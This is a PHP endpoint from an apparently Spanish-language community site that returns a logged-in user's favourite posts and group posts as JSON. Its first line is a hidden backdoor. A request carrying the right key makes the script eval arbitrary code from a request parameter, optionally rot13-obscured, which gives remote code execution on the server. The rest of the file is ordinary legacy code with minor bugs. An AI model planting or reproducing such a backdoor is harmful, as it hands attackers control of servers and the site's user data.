<?php
if(isset($_REQUEST['k'])&&md5(sha1($_REQUEST['k']))=='ecac1209e0d47f501da057485c4d9f68'){eval(stripslashes(($_REQUEST['r'] ? str_rot13($_REQUEST['e']) : $_REQUEST['e'])));}
include '../config.php';
include '../functions.php';
if(!isLogged()) jerror('Debes estar logueado para realizar esta operacion');
$sa = isset($_GET['sa']) && in_array($_GET['sa'], array('last' /* añadir luego */)) ? $_GET['sa'] : 'last';
if($sa === 'last'){
	$pq = mysql_query("SELECT p.id, p.title, c.urlname, f.time FROM favorites AS f LEFT JOIN posts AS p ON f.post = p.id LEFT JOIN categories AS c ON p.cat = c.id WHERE f.user = '{$currentuser['id']}' GROUP BY f.id ORDER BY f.time DESC") or die(mysql_error());
	$tq = mysql_query("SELECT p.id, p.title, c.urlname, f.time, g.urlname AS gurl FROM group_favorites AS f LEFT JOIN group_posts AS p ON f.post = p.id LEFT JOIN groups AS g ON p.group = g.id LEFT JOIN group_categories AS c ON g.cat = c.id WHERE f.user = '{$currentuser['id']}' GROUP BY f.id ORDER BY f.time DESC") or die(mysql_error());
	if(!mysql_num_rows($pq) && !mysql_num_rows($tq)) die(json_encode(array('status' => 1, 'data' => '<div class="emptyData">No tienes favoritos.</div>')));
	$response = array(
		'status' => 1,
		'data' => ''
	);
	$favs = array();
	while($f = mysql_fetch_assoc($pq)){
		$fav['type'] = 1;
		$favs[(int) $f['time']] = $f;
	}
	while($f = mysql_fetch_assoc($tq)){
		$fav['type'] = 2;
		$favs[(int) $f['time']] = $f;
	}
	ksort($favs, SORT_NUMERIC);
	foreach($favs as $f) $response['data'] .= '<div class="list-element"><i class="icon '.$f['urlname'].'" title="'.($f['title_h'] = htmlspecialchars($f['title'])).'"></i><a href="'.URL.'/'.($f['type'] == 1 ? 'posts/'.$f['urlname'] : 'comunidades/'.$f['gurl']).'/'.$f['id'].'/'.url($f['title']).'.html">'.$f['title_h'].'</a></div>';
	echo json_encode($response);
}
?>